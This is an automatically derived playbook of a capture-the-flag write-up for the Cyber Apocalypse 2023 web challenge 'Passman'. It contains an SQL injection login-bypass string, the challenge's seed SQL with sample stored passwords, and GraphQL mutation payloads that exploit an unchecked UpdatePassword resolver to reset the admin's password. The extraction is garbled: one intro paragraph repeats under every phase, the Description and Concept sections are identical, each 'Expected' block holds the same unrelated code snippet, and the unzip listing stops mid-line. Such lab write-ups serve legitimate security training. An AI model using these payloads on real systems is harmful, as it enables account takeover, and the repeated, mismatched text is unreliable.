# Passman

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE149D264D65D703`
> Repository: siunam321/CTF-Writeups
> Original path: Cyber-Apocalypse-2023/Web/Passman/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Passman/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Cyber Apocalypse 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Passman and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, file, john, docker

## Phases

### enumeration: Enumeration

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like ' OR 1=1-- -: Nope. Alright, let's read the source code: In entrypoint.sh, we can see the MySQL database schema, and where's the flag: That being said, our goal seems like is to login as user admin. Also, in views/database.js, ALL SQL query are prepared: Which means we can't do SQL injection on those SQL queries. However, I notice something interesting

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Passman)-[2023.03.18|22:02:47(HKT)]
└> file web_passman.zip
web_passman.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Passman)-[2023.03.18|22:02:50(HKT)]
└> unzip web_passman.zip
Archive:  web_passman.zip
   creating: web_passman/
   creating: web_passman/config/
  inflating: web_passman/config/supervisord.conf
  inflating: web_passman/Dockerfile
  inflating: web_passman/build-docker.sh
   creating: web_passman/challenge/
  inflating: web_passman/challenge/database.js
   creating: web_passman/challenge/middleware/
  inflating: web_passman/challenge/middleware/AuthMiddleware.js
  inflating: web_passman/challenge/index.js
  inflating: web_passman/challenge/package.json
   creating: web_passman/challenge/static/
   creating: web_passman/challenge/static/vendors/
   creating: web_passman/challenge/static/vendors/mdi/
   creating: web_passman/challenge/static/vendors/mdi/css/
  inflating: web_passman/challenge/static/vendors/mdi/css/materialdesignicons.min.css
  inflating: web_passman/challenge/static/vendors/mdi/css/materialdesignicons.min.css.map
   creating: web_passman/challenge/static/vendors/mdi/fonts/
  inflating: web_passman/challenge/static/vendors/mdi/fonts/materialdesignicons-webfont.woff2
  inflating: web_passman/challenge/static/vendors/mdi/fonts/materialdesignicons-webfont.svg
  inflating: web_passman/challenge/static/vendors/mdi/fonts/materialdesignicons-webfont.eot
  inflating: web_passman/challenge/static/vendors/mdi/fonts/materialdesignicons-webfont.woff
  inflating: web_passman/challenge/static/vendors/mdi/fonts/materialdesignicons-webfont.ttf
   creating: web_passman/challenge/static/vendors/base/
  inflating: web_passman/challenge/static/vendors/base/vendor.bundle.base.js
  inflating: web_passman/challenge/static/vendors/base/vendor.bundle.base.css
   creating: web_passman/challenge/static/css/
  inflating: web_passman/challenge/static/css/bootstrap.min.css
  inflating: web_passman/challenge/static/css/normalize.min.css
  inflating: web_passman/challenge/static/css/canvas.css
  inflating: web_passman/challenge/static/css/style.css
   creating: web_passman/challenge/static/images/
  inflating: web_passman/challenge/static/images/logo.png
   creating: web_passman/challenge/static/js/
  inflating: web_passman/challenge/static/js/off-canvas.js
  inflating: web_passman/challenge/static/js/register.js
  inflating: web_passman/challenge/static/js/login.js
  inflating: web_passman/challenge/static/js/particles.min.js
  inflating: web_passman/challenge/static/js/hoverable-collapse.js
  inflating: web_passman/challenge/static/js/dashboard.js
  inflating: web_passman/challenge/static/js/template.js
  inflating: web_passman/challenge/static/js/app.js
  inflating: web_passman/challenge/static/js/jquery.js
   creating: web_passman/challenge/static/fonts/
   creating: web_passman/challenge/static/fonts/Roboto/
  inflating
```

**Expected:** [...]
async registerUser(email, username, password) {
    return new Promise(async (resolve, reject) => {
        let stmt = `INSERT INTO users(email, username, password) VALUES(?, ?, ?)`;
        this.connection.query(
            stmt,
            [
                String(email),
                String(username),
                String(password)
            ],
            (err, _) => {
                if(err)
                    reject(err);
                resolve()
            }
        )
    });
}
[...]

### enumeration: Enumeration (command 2)

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like ' OR 1=1-- -: Nope. Alright, let's read the source code: In entrypoint.sh, we can see the MySQL database schema, and where's the flag: That being said, our goal seems like is to login as user admin. Also, in views/database.js, ALL SQL query are prepared: Which means we can't do SQL injection on those SQL queries. However, I notice something interesting

```bash
mysql -u root << EOF
CREATE DATABASE passman;

CREATE TABLE passman.users (
    id          INT NOT NULL AUTO_INCREMENT,
    username    VARCHAR(256) UNIQUE NOT NULL,
    password    VARCHAR(256) NOT NULL,
    email       VARCHAR(256) UNIQUE NOT NULL,
    is_admin    INT NOT NULL DEFAULT 0,
    PRIMARY KEY (id)
);

INSERT INTO passman.users (username, password, email, is_admin)
VALUES
    ('admin', '$(genPass)', 'admin@passman.htb', 1),
    ('louisbarnett', '$(genPass)', 'louis_p_barnett@mailinator.com', 0),
    ('ninaviola', '$(genPass)', 'ninaviola57331@mailinator.com', 0),
    ('alvinfisher', '$(genPass)', 'alvinfisher1979@mailinator.com', 0);

CREATE TABLE IF NOT EXISTS passman.saved_passwords (
    id         INT NOT NULL AUTO_INCREMENT,
    owner      VARCHAR(256) NOT NULL,
    type       VARCHAR(256) NOT NULL,
    address    VARCHAR(256) NOT NULL,
    username   VARCHAR(256) NOT NULL,
    password   VARCHAR(256) NOT NULL,
    note       VARCHAR(256) NOT NULL,
    PRIMARY KEY (id)
);

INSERT INTO passman.saved_passwords (owner, type, address, username, password, note)
VALUES
    ('admin', 'Web', 'igms.htb', 'admin', '<REDACTED_FLAG>', 'password'),
    ('louisbarnett', 'Web', 'spotify.com', 'louisbarnett', 'YMgC41@)pT+BV', 'student sub'),
    ('louisbarnett', 'Email', 'dmail.com', 'louisbarnett@dmail.com', 'L-~I6pOy42MYY#y', 'private mail'),
    ('ninaviola', 'Web', 'office365.com', 'ninaviola1', 'OfficeSpace##1', 'company email'),
    ('alvinfisher', 'App', 'Netflix', 'alvinfisher1979', 'efQKL2pJAWDM46L7', 'Family Netflix'),
    ('alvinfisher', 'Web', 'twitter.com', 'alvinfisher1979', '7wYz9pbbaH3S64LG', 'old twitter account');

GRANT ALL ON passman.* TO 'passman'@'%' IDENTIFIED BY 'passman' WITH GRANT OPTION;
FLUSH PRIVILEGES;
EOF
```

**Expected:** [...]
async registerUser(email, username, password) {
    return new Promise(async (resolve, reject) => {
        let stmt = `INSERT INTO users(email, username, password) VALUES(?, ?, ?)`;
        this.connection.query(
            stmt,
            [
                String(email),
                String(username),
                String(password)
            ],
            (err, _) => {
                if(err)
                    reject(err);
                resolve()
            }
        )
    });
}
[...]

### enumeration: Enumeration (command 3)

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like ' OR 1=1-- -: Nope. Alright, let's read the source code: In entrypoint.sh, we can see the MySQL database schema, and where's the flag: That being said, our goal seems like is to login as user admin. Also, in views/database.js, ALL SQL query are prepared: Which means we can't do SQL injection on those SQL queries. However, I notice something interesting

```js
async loginUser(username, password) {
    return new Promise(async (resolve, reject) => {
        let stmt = `SELECT username, is_admin FROM users WHERE username = ? and password = ?`;
        this.connection.query(
            stmt,
            [
                String(username),
                String(password)
            ],
            (err, result) => {
                if(err)
                    reject(err)
                try {
                    resolve(JSON.parse(JSON.stringify(result)))
                }
                catch (e) {
                    reject(e)
                }
            }
        )
    });
}
```

**Expected:** [...]
async registerUser(email, username, password) {
    return new Promise(async (resolve, reject) => {
        let stmt = `INSERT INTO users(email, username, password) VALUES(?, ?, ?)`;
        this.connection.query(
            stmt,
            [
                String(email),
                String(username),
                String(password)
            ],
            (err, _) => {
                if(err)
                    reject(err);
                resolve()
            }
        )
    });
}
[...]

### exploitation: Exploitation

Since the UpdatePassword looks very, very interesting for us, let's dive in to that! We can see that it requires 2 arguments: username, password. Then, it'll update the password using the updatePassword() function from db. Now, since *there's no validation, no check for correct username, we can update any users' password!* That being said, we can first try to update our own password! No error! Let's login with the new password: It worked!!! With that said, we can update user admin's password!! (

```js
UpdatePassword: {
    type: ResponseType,
    args: {
        username: { type: new GraphQLNonNull(GraphQLString) },
        password: { type: new GraphQLNonNull(GraphQLString) }
    },
    resolve: async (root, args, request) => {
        return new Promise((resolve, reject) => {
            if (!request.user) return reject(new GraphQLError('Authentication required!'));

            db.updatePassword(args.username, args.password)
                .then(() => resolve(response("Password updated successfully!")))
                .catch(err => reject(new GraphQLError(err)));
        });
    }
},
```

### exploitation: Exploitation (command 2)

Since the UpdatePassword looks very, very interesting for us, let's dive in to that! We can see that it requires 2 arguments: username, password. Then, it'll update the password using the updatePassword() function from db. Now, since *there's no validation, no check for correct username, we can update any users' password!* That being said, we can first try to update our own password! No error! Let's login with the new password: It worked!!! With that said, we can update user admin's password!! (

Documented artifact:
{
    "query": "mutation($username: String!, $password: <REDACTED_SECRET> { UpdatePassword(username: $username, password: <REDACTED_SECRET> { message, token } }",
    "variables": {
        "username": "siunam",
        "password": "password123"
    }
}

### exploitation: Exploitation (command 3)

Since the UpdatePassword looks very, very interesting for us, let's dive in to that! We can see that it requires 2 arguments: username, password. Then, it'll update the password using the updatePassword() function from db. Now, since *there's no validation, no check for correct username, we can update any users' password!* That being said, we can first try to update our own password! No error! Let's login with the new password: It worked!!! With that said, we can update user admin's password!! (

Documented artifact:
{
    "query": "mutation($username: String!, $password: <REDACTED_SECRET> { UpdatePassword(username: $username, password: <REDACTED_SECRET> { message, token } }",
    "variables": {
        "username": "admin",
        "password": "pwned"
    }
}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Cyber-Apocalypse-2023/Web/Passman/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Passman/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
